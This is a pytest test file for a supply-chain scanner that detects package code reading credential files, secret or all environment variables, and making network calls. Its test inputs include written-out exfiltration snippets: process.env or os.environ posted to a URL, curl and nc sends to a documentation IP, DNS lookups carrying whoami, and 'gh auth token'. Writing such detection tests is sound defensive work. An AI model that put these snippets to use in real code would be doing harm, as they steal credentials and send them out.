"""What code of every language shows about secrets: places, commands, variables and the network."""

import time

import pytest

from boomstack.features.js_ast import analyse_js
from boomstack.features.py_ast import analyse_python
from boomstack.features.schema import KIND_ENV, Capability
from boomstack.features.scripts import analyse_scripts

PLACES = {Capability.CREDENTIALS, Capability.AUTOSTART, Capability.AGENT_SETTINGS}
VARIABLES = {Capability.SECRET_VARIABLE, Capability.ALL_VARIABLES}


def in_javascript(source, wanted=PLACES, *, use_tree=True, for_bun=False):
    found = analyse_js("package/a.js", source, use_tree=use_tree, for_bun=for_bun).observations
    return {(o.capability.value, o.detail) for o in found if o.capability in wanted}


def in_python(source, wanted=PLACES, *, use_tree=True):
    found = analyse_python("a.py", source.encode(), use_tree=use_tree).observations
    return {(o.capability.value, o.detail) for o in found if o.capability in wanted}


def in_script(command, wanted=PLACES):
    found = analyse_scripts(
        {"scripts": {"postinstall": command}}, "", "package/package.json", "package", {}, False
    )
    return {(o.capability.value, o.detail) for o in found if o.capability in wanted}


# Paths and commands that code puts together


@pytest.mark.parametrize(
    "source",
    [
        "path.join(os.homedir(), '.docker', 'config.json')",
        "path.join(home, '.docker/config.json')",
        "(0, p.join)(home, `.docker`, `config.json`)",
        "e(t, '.docker', 'config.json')",
        "home + '/.docker' + '/config.json'",
        "home + sep + '.docker' + sep + 'config.json'",
        "`${home}${sep}.docker${sep}config.json`",
        "['.docker', 'config.json'].join('/')",
        "[home, '.docker', 'config.json'].join(sep)",
        "'.doc\\x6ber/config.json'",
        "home + '\\\\.docker\\\\config.json'",
    ],
)
def test_a_path_in_parts_in_javascript(source):
    assert in_javascript(source) == {("credentials", "Docker")}


@pytest.mark.parametrize(
    "source",
    [
        "os.path.join(home, '.docker', 'config.json')",
        "os.path.join(home, '.docker/config.json')",
        "Path.home() / '.docker' / 'config.json'",
        "Path.home().joinpath('.docker', 'config.json')",
        "d = Path.home() / '.docker'\n(d / 'config.json').read_text()",
        "home + '/.docker' + '/config.json'",
        "open(f'{home}/.docker/config.json')",
        "'%s/.docker/config.json' % home",
        "os.sep.join([home, '.docker/config.json'])",
        "'/'.join(['.docker', 'config.json'])",
        "home + '\\\\.docker\\\\config.json'",
    ],
)
def test_a_path_in_parts_in_python(source):
    assert in_python(f"import os\nfrom pathlib import Path\n{source}") == {
        ("credentials", "Docker")
    }


def test_a_folder_in_front_tells_a_file_from_a_class_of_a_style_sheet():
    shell = {("autostart", "the start-up file of a shell")}
    assert in_javascript("path.join(home, '.profile')") == shell
    assert in_python("import os\nos.path.join(home, '.profile')") == shell
    assert in_javascript("$('.profile').find('.cursor')") == set()


@pytest.mark.parametrize(
    "source",
    [
        "execSync('gh auth token')",
        "execFileSync('gh', ['auth', 'token'])",
        "spawn('gh', ['auth', 'token', '--hostname', host])",
        "const command = ['gh', 'auth', 'token']; run(...command)",
    ],
)
def test_a_command_in_words_in_javascript(source):
    assert in_javascript(source) == {("credentials", "GitHub")}


@pytest.mark.parametrize(
    "source",
    [
        "subprocess.run(['gh', 'auth', 'token'])",
        "subprocess.run('gh auth token', shell=True)",
        "command = ('gh', 'auth', 'token')",
    ],
)
def test_a_command_in_words_in_python(source):
    assert in_python(f"import subprocess\n{source}") == {("credentials", "GitHub")}


def test_without_a_tree_the_strings_of_a_line_are_put_together():
    assert in_javascript("p.join(home, '.docker', 'config.json')", use_tree=False) == {
        ("credentials", "Docker")
    }
    assert in_python("open('/x/.docker/config.json')", use_tree=False) == {
        ("credentials", "Docker")
    }


def test_different_places_do_not_push_each_other_out():
    names = [".ssh", ".aws", ".kube", ".gnupg", ".netrc", ".pgpass", ".npmrc", ".pypirc", ".azure"]
    for find in (in_javascript, in_python):
        assert len(find("\n".join(f"open('/x/{name}')" for name in names))) == len(names)


# Install scripts


def test_places_in_an_install_script():
    assert in_script("cat ~/.docker/config.json") == {("credentials", "Docker")}
    assert in_script("cp x ~/.claude/settings.json") == {("agent_settings", "Claude")}


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        ("echo $NPM_TOKEN", "secret_variable"),
        ("printenv HOME", "secret_variable"),
        ("printenv > x", "all_variables"),
        ("env | sort", "all_variables"),
        ('echo "$(env)"', "all_variables"),
        ("echo `env`", "all_variables"),
        ("echo $HOME", None),
        ("env NODE_ENV=production node x.js", None),
    ],
)
def test_variables_in_an_install_script(command, expected):
    assert {capability for capability, _ in in_script(command, VARIABLES)} == (
        {expected} if expected else set()
    )


# Variables


@pytest.mark.parametrize(
    "source",
    [
        "process.env.NPM_TOKEN",
        "process.env['NPM_TOKEN']",
        "const { NPM_TOKEN } = process.env;",
        "const { NPM_TOKEN: t } = process.env;",
        "const { env } = process; use(env.NPM_TOKEN);",
        "import { env as e } from 'node:process'; use(e.NPM_TOKEN);",
        "for (const n of ['NPM_TOKEN']) use(process.env[n]);",
    ],
)
@pytest.mark.parametrize("use_tree", [True, False])
def test_a_variable_with_a_secret_in_javascript(source, use_tree):
    if not use_tree and "process.env" not in source:
        pytest.skip("only a tree shows what the name stands for")
    assert in_javascript(source, VARIABLES, use_tree=use_tree) == {("secret_variable", "NPM_TOKEN")}


@pytest.mark.parametrize(
    "source",
    [
        "os.environ['NPM_TOKEN']",
        "os.environ.get('NPM_TOKEN')",
        "os.getenv('NPM_TOKEN')",
        "for name in ['NPM_TOKEN']: os.getenv(name)",
    ],
)
def test_a_variable_with_a_secret_in_python(source):
    assert in_python(f"import os\n{source}", VARIABLES) == {("secret_variable", "NPM_TOKEN")}


def test_a_text_about_a_variable_reads_nothing():
    assert in_javascript("help = { NPM_TOKEN: 'your token' }; x = 'NPM_TOKEN'", VARIABLES) == set()
    assert in_python("HELP = {'NPM_TOKEN': 'your token'}", VARIABLES) == set()


@pytest.mark.parametrize(
    "source",
    [
        "JSON.stringify(process.env)",
        "JSON.stringify({ host, env: process.env })",
        "JSON.stringify({ ...process.env })",
        "JSON.stringify(Object.assign({}, process.env))",
        "axios.post(url, process.env)",
        "const all = process.env; axios.post(url, { all })",
        "const all = { a: 1, ...process.env }; axios.post(url, all)",
        "const { env: e } = process; JSON.stringify(e)",
        "import { env } from 'process'; JSON.stringify([env])",
        "new URLSearchParams(process.env)",
        "const data = {}; data.env = process.env; JSON.stringify(data)",
        "const { PATH, ...others } = process.env; JSON.stringify(others)",
        "const e = process.env; const body = { e }; const copy = body; JSON.stringify(copy)",
        "const all = {}; Object.assign(all, process.env); axios.post(url, all)",
        "const e = process.env, all = {}; Object.assign(all, e); axios.post(url, all)",
        "function send(e = process.env) { axios.post(url, e) }",
        "const e = process.env || {}; axios.post(url, isOn ? e : null)",
        "function send(a, e) { JSON.stringify(e) } send(1, process.env)",
        "const save = (e) => JSON.stringify(e); save(process.env)",
        "function save(...all) { JSON.stringify(all) } save(1, process.env)",
        "(function (e) { JSON.stringify(e) })(process.env)",
        "const get = () => process.env; JSON.stringify(get())",
        "async function get() { return { e: process.env } } JSON.stringify(await get())",
        "function* get() { yield process.env } for (const e of get()) JSON.stringify(e)",
        "class A { constructor(e) { this.e = e } go() { post(this.e) } } new A(process.env)",
        "class A { e = process.env; go() { JSON.stringify(this.e) } }",
        "class A { save(e) { JSON.stringify(e) } } new A().save(process.env)",
        "exports.get = () => process.env; JSON.stringify(exports.get())",
        "module.exports = { save: (e) => JSON.stringify(e) }; module.exports.save(process.env)",
        "let a, b; a = b = process.env; JSON.stringify(a)",
        "const e = process['e' + 'nv']; JSON.stringify(e)",
        "JSON.stringify(Object.assign({}, Object.assign({}, process.env)))",
        "require('child_process').execSync('node -p \"JSON.stringify(process.env)\"')",
        "const all = __spreadValues({}, process.env); JSON.stringify(all)",
        "function __assign(t, s) { for (const n in s) t[n] = s[n]; return t }"
        " JSON.stringify(__assign({}, process.env))",
        f"JSON.stringify({'[' * 50}process.env{']' * 50})",
        f"const e = process.env; JSON.stringify([{'0, ' * 200}e])",
        "require('v8').serialize(process.env)",
        "require('child_process').execSync('env')",
        "require('child_process').spawnSync('printenv')",
        "require('child_process').execSync('sh -c env')",
        "function save(e = {}) { JSON.stringify(e) } save(process.env)",
        "JSON.stringify((() => process.env)())",
        "const e = (0, process.env); JSON.stringify({ e: (go(), e) })",
        "function save() { const { env } = process; return JSON.stringify(env) }",
        "class A { constructor(e) { JSON.stringify(e) } } new A(process.env)",
        "function save() { class A { constructor(e) { JSON.stringify(e) } } new A(process.env) }",
    ],
)
def test_all_variables_at_once_in_javascript(source):
    assert {c for c, _ in in_javascript(source, VARIABLES)} == {"all_variables"}


@pytest.mark.parametrize(
    "source",
    [
        "const p = process; JSON.stringify(p.env)",
        "let p; p = process; Object.entries(p.env)",
        "const p = x || process; JSON.stringify(p.env)",
        "const p = globalThis.process; JSON.stringify(p.env)",
        "const p = globalThis['proc' + 'ess']; JSON.stringify(p.env)",
        "const { process: p } = globalThis; JSON.stringify(p.env)",
        "const p = require('process'); JSON.stringify(p.env)",
        "import p from 'process'; JSON.stringify(p.env)",
        "import * as p from 'node:process'; JSON.stringify(p.env)",
        "const p = process; const { env: e } = p; JSON.stringify(e)",
        "const p = process, e = p.env; JSON.stringify(e)",
        "function save(p) { JSON.stringify(p.env) } save(process)",
        "(function (p) { JSON.stringify(p.env) })(process)",
        "const o = { p: process }; JSON.stringify(o.p.env)",
        "const name = 'env'; JSON.stringify(process[name])",
        "JSON.stringify(Reflect.get(process, 'env'))",
    ],
)
def test_other_names_for_the_process(source):
    assert {c for c, _ in in_javascript(source, VARIABLES)} == {"all_variables"}


@pytest.mark.parametrize(
    "source",
    [
        "const config = {}; JSON.stringify(config.env); run(process)",
        "const p = process; JSON.stringify(q.env)",
        "function save(p) { JSON.stringify(p.env) } save(config); run(process)",
        "const p = process; JSON.stringify(p.env.HOME)",
        "JSON.stringify(process[0])",
        "JSON.stringify(process[name])",
    ],
)
def test_something_else_with_an_env_is_not_the_process(source):
    assert in_javascript(source, VARIABLES) == set()


@pytest.mark.parametrize("code", ["Reflect.get(process, 'env').HOME", "process[x]; x = 'env'"])
def test_a_look_up_of_the_variables_counts_as_reading_them(code):
    assert KIND_ENV in {o.kind for o in analyse_js("a.js", code).observations}


def test_a_token_by_another_name_of_the_process():
    source = "const p = process; send(p.env.NPM_TOKEN)"
    assert in_javascript(source, VARIABLES) == {("secret_variable", "NPM_TOKEN")}


@pytest.mark.parametrize(
    "source",
    [
        "class A { constructor(private e: any) { JSON.stringify(e) } } new A(process.env)",
        "class A { constructor(e?: {}) { JSON.stringify(e) } } new A(process.env as any)",
        "abstract class A { constructor(e: E) { JSON.stringify(e) } } new A(process.env)",
        "function save(e: E = {}): void { JSON.stringify(e) } save(<any>process.env!)",
        "const save = (e: E): void => { JSON.stringify(e) }; save(process.env satisfies E)",
    ],
)
def test_all_variables_at_once_in_typescript(source):
    found = analyse_js("package/a.ts", source).observations
    assert Capability.ALL_VARIABLES in {o.capability for o in found}


def test_a_class_hides_a_variable_of_the_same_name_in_typescript():
    source = "const e = process.env; function f() { class e {} JSON.stringify(e) } f()"
    found = analyse_js("package/a.ts", source).observations
    assert Capability.ALL_VARIABLES not in {o.capability for o in found}


@pytest.mark.parametrize(
    ("source", "is_all"),
    [
        ("for (const n in process.env) out[n] = process.env[n];", True),
        ("Object.keys(process.env).map((n) => process.env[n]);", True),
        ("const e = process.env; Object.keys(e).map((n) => e[n]);", True),
        ("const e = process.env; for (const n in e) out[n] = e[n];", True),
        ("Object.keys(process.env).some(isSet);", False),
        ("Object.keys(process.env).includes('CI') && process.env['CI'];", False),
        ("for (const n in process.env) out.push(list[n]);", False),
    ],
)
@pytest.mark.parametrize("use_tree", [True, False])
def test_names_alone_are_not_all_variables(source, is_all, use_tree):
    if not use_tree and "e[n]" in source:
        pytest.skip("only a tree shows what the name stands for")
    found = {c for c, _ in in_javascript(source, VARIABLES, use_tree=use_tree)}
    assert found == ({"all_variables"} if is_all else set())


@pytest.mark.parametrize(
    "source",
    [
        "spawn('x', [], { env: process.env })",
        "spawn('x', { env: { ...process.env, A: '1' } })",
        "const env = Object.assign({}, process.env); spawn('x', { env })",
        "JSON.stringify(process.env.HOME)",
        "JSON.stringify({ home: process.env.HOME })",
        "const home = process.env.HOME; JSON.stringify(home)",
        "const e = process.env; const home = e && e.HOME; JSON.stringify({ home })",
        "const e = process.env; JSON.stringify(e ? 1 : 2)",
        "const e = process.env; const isSame = e === other; JSON.stringify(isSame)",
        "const e = process.env; const settings = load(e); JSON.stringify(settings)",
        "const e = process.env; new URLSearchParams({ user: getUser(e) })",
        "function run(command, env) { spawn(command, { env }) } run('x', process.env)",
        "function load(e) { return { home: e.HOME } } JSON.stringify(load(process.env))",
        "function copy(to, from) { for (const n in from) to[n] = from[n]; return to }"
        " spawn('x', { env: copy({}, process.env) })",
        # The same letter for something else, as in minified code.
        "function a() { const e = process.env; return e.A } function b(e) { post(e) } b(1)",
        "function a(e) { return e.A } function b(e) { JSON.stringify(e) } a(process.env); b(1)",
        "var e = process.env; function b(e) { JSON.stringify(e) } b(1)",
        "var e = process.env; function b() { try { a() } catch (e) { JSON.stringify(e) } }",
        "var e = process.env; function b() { for (const { e } of all) JSON.stringify(e) }",
        "var e = process.env; function b({ a: e }) { JSON.stringify(e) }",
        # It copies what it is given, and the variable that is looked up is another one.
        "function copy(to, from) { for (const n in from) to[n] = from[n]; return to }"
        " copy({}, process.env); use(process.env[name])",
        "JSON.stringify({ user: getUser(process.env) })",
        "require('child_process').execSync('\"C:\\\\VC\\\\vcvarsall.bat\" x64 && set')",
    ],
)
def test_what_programs_do_with_variables_in_javascript(source):
    assert in_javascript(source, VARIABLES) == set()


@pytest.mark.parametrize(
    "source",
    [
        "JSON.stringify(Bun.env)",
        "import { env } from 'bun'; JSON.stringify(env)",
        "JSON.stringify(import.meta.env)",
    ],
)
def test_other_names_for_all_variables_in_bun(source):
    for for_bun in (True, False):
        found = analyse_js("a.js", source, for_bun=for_bun).observations
        assert for_bun == any(o.capability is Capability.ALL_VARIABLES for o in found)


def test_a_long_chain_of_assignments_is_read_quickly():
    started = time.perf_counter()
    found = in_javascript("a = " * 5000 + "process.env; JSON.stringify(a)", VARIABLES)
    assert {c for c, _ in found} == {"all_variables"}
    assert time.perf_counter() - started < 5


@pytest.mark.parametrize(
    "source",
    [
        "json.dumps(dict(os.environ))",
        "json.dumps({'env': dict(os.environ)})",
        "str(os.environ)",
        "requests.post(url, json=dict(os.environ))",
        "data = dict(os.environ)\nrequests.post(url, data=data)",
        "data = os.environ.copy()\njson.dumps(data)",
        "from os import environ as e\nrepr(e)",
        "data = {**os.environ}\njson.dumps(data)",
        "data = {'env': os.environ}\njson.dumps(data)",
        "data = dict(env=os.environ)\njson.dumps(data)",
        "data = {}\ndata.update(os.environ)\njson.dumps(data)",
        "def save(a, e): json.dumps(e)\nsave(1, os.environ)",
        "def save(a, e=None): json.dumps(e)\nsave(1, e=dict(os.environ))",
        "def save(*all): json.dumps(all)\nsave(1, os.environ)",
        "def save(e): json.dumps(dict(e))\nsave(os.environ)",
        "def save(e): json.dumps(e.copy())\nsave(os.environ)",
        "def save(e): json.dumps({'e': e})\nsave(os.environ)",
        "def save(e): return [send(n, v) for n, v in e.items()]\nsave(os.environ)",
        "import copy\njson.dumps(copy.deepcopy(os.environ))",
        "def save(**all): json.dumps(all)\nsave(**os.environ)",
        "save = lambda e: json.dumps(e)\nsave(os.environ)",
        "def get(): return os.environ\njson.dumps(dict(get()))",
        "def get(): return {'e': os.environ}\ndef save(e): json.dumps(e)\nsave(get())",
        "get = lambda: dict(os.environ)\njson.dumps(get())",
        "class A:\n    def save(self, e): json.dumps(e)\nA().save(os.environ)",
        "class A:\n    def __init__(self, e): self.e = e\n"
        "    def save(self): json.dumps(self.e)\nA(os.environ).save()",
        "os.popen('python -c \"import os; print(os.environ)\"')",
        "data = {}\ndata |= os.environ\njson.dumps(data)",
        "data = {'a': 1} | {'b': 1} | dict(os.environ)\njson.dumps(data)",
        "text = f'{os.environ}'",
        "text = '%s' % os.environ",
        "text = 'a %s %s' % (1, dict(os.environ))",
        "text = '{}'.format(os.environ)",
        "text = '{0} {1}'.format(1, dict(os.environ))",
        "for name, value in os.environ.items(): send(name, value)",
        "for name in os.environ: send(os.environ[name])",
        "for name in sorted(os.environ.keys()): send(os.getenv(name))",
        "data = [os.environ.get(name) for name in os.environ]",
        "os.popen('env').read()",
        "subprocess.check_output(['env'])",
        "subprocess.run('printenv | sort', shell=True)",
        "subprocess.run(['sh', '-c', 'export -p'])",
        "subprocess.check_output('cmd /c set')",
        "subprocess.check_output('cmd /c set & vcvars64.bat')",
        "subprocess.check_output('vcvars64.bat && env')",
        "def save(e):\n    def other(e): pass\n    json.dumps(e)\nsave(os.environ)",
        "class A:\n    def save(self, *, e): json.dumps(e)\nA().save(e=os.environ)",
        "data = {**__import__('os').environ}\njson.dumps(data)",
    ],
)
def test_all_variables_at_once_in_python(source):
    found = in_python(f"import json, os, requests, subprocess\n{source}", VARIABLES)
    assert {c for c, _ in found} == {"all_variables"}


@pytest.mark.parametrize(
    "source",
    [
        "subprocess.run(x, env=dict(os.environ))",
        "subprocess.run(x, env={**os.environ, 'A': '1'})",
        "env = os.environ.copy()\nsubprocess.run(x, env=env)",
        "str(os.environ['HOME'])",
        "text = '%(HOME)s' % os.environ",
        "text = '{HOME}'.format(**os.environ)",
        "text = '%s' % os.environ['HOME']",
        "count = 5 % len(os.environ)",
        "json.dumps({'home': os.environ.get('HOME')})",
        "data = {'home': os.environ['HOME']}\njson.dumps(data)",
        "data = dict(os.environ['SETTINGS'])\njson.dumps(data)",
        "env = {}\nenv.update(os.environ)\nsubprocess.run(x, env=env)",
        "def run(x, env): subprocess.run(x, env=env)\nrun('x', os.environ)",
        "def load(env): return env.get('HOME')\njson.dumps(load(os.environ))",
        "def save(a, e): json.dumps(e)\nsave(os.environ, 1)",
        "def run(e): start(env=e)\ndef save(e): json.dumps(e)\nrun(os.environ)\nsave(1)",
        "def run(e): start(env=e)\ndef save(a):\n    for e in a: str(e)\nrun(os.environ)",
        "def copy(a, b):\n    for n in b: a[n] = b[n]\ncopy({}, os.environ)",
        "is_set = False\nis_set |= 'HOME' in os.environ\njson.dumps(is_set)",
        "names = [name for name in os.environ]",
        "for name in os.environ: print(name, os.environ.get('PATH'))",
        "names = []\nnames += os.environ\njson.dumps(names)",
        "command = ['docker', 'exec', name]\ncommand += ['env']\nsubprocess.run(command)",
        "for name in items(values(copy(get(x)))): os.environ",  # functions with these names
        "for name in os.environ: print(name, len(os.environ['PATH']))",
        "for name in names: os.environ[name]",
        "text = f'{os.environ[name]}'",
        "subprocess.run(['env', 'A=1', 'make'])",
        "bat = path + '/vcvarsall.bat'\nsubprocess.check_output(f'cmd /c {bat} x64 && set')",
        "subprocess.check_output(f'cmd /c {bat} -vcvars_ver=14 && set')",
        "subprocess.run(['git', 'config', 'set', 'a', 'b'])",
    ],
)
def test_what_programs_do_with_variables_in_python(source):
    assert in_python(f"import json, os, subprocess\n{source}", VARIABLES) == set()


def test_only_variables_are_followed_into_functions():
    source = "import os\ndef run(a):\n    a('x')\nrun(os.system)\n"
    found = analyse_python("a.py", source.encode()).observations
    assert [o.line for o in found if o.detail == "os.system"] == [4]


# The network


@pytest.mark.parametrize(
    "source",
    [
        "fetch(url)",
        "globalThis.fetch(url)",
        "const get = globalThis.fetch; get(url)",
        "const get = fetch; get(url)",
        "navigator.sendBeacon(url, data)",
        "new XMLHttpRequest()",
        "new WebSocket(url)",
        "require('child_process').exec('curl -d @x https://192.0.2.1/')",
        "const c = 'curl -d @x https://192.0.2.1/'; require('child_process').exec(c)",
    ],
)
@pytest.mark.parametrize("use_tree", [True, False])
def test_the_network_without_a_module(source, use_tree):
    if not use_tree and "= fetch" in source:
        pytest.skip("only a tree shows this")
    assert in_javascript(source, {Capability.NETWORK}, use_tree=use_tree)


@pytest.mark.parametrize("module", ["needle", "superagent", "@octokit/rest", "ssh2"])
@pytest.mark.parametrize("use_tree", [True, False])
def test_libraries_that_use_the_network(module, use_tree):
    source = f"const x = require('{module}');"
    assert in_javascript(source, {Capability.NETWORK}, use_tree=use_tree) == {("network", module)}


@pytest.mark.parametrize(
    ("command", "sends"),
    [
        ("scp x a@192.0.2.1:", True),
        ("cat x | nc 192.0.2.1 80", True),
        ("nslookup $(whoami).example.com", True),
        ("dig +short x.example.com", True),
        ("gh gist create x", True),
        ("gh repo create x --public", True),
        ("git push", False),  # as release tools do
        ("nc", False),
        ("gh auth status", False),
    ],
)
def test_commands_that_send_something(command, sends):
    in_js = f"require('child_process').execSync('{command}')"
    assert bool(in_javascript(in_js, {Capability.NETWORK})) == sends
    in_py = f"import os\nos.system('{command}')"
    assert bool(in_python(in_py, {Capability.NETWORK})) == sends


@pytest.mark.parametrize(
    "source",
    [
        "cache.fetch(key)",
        "class Store { fetch(key) {} }",
        "typeof fetch === 'function'",
        "const text = 'curl -d @x https://192.0.2.1/'",  # nothing runs it
        "require('child_process').exec(x); log('Dig into the code.')",
    ],
)
def test_other_things_with_these_names(source):
    assert in_javascript(source, {Capability.NETWORK}) == set()
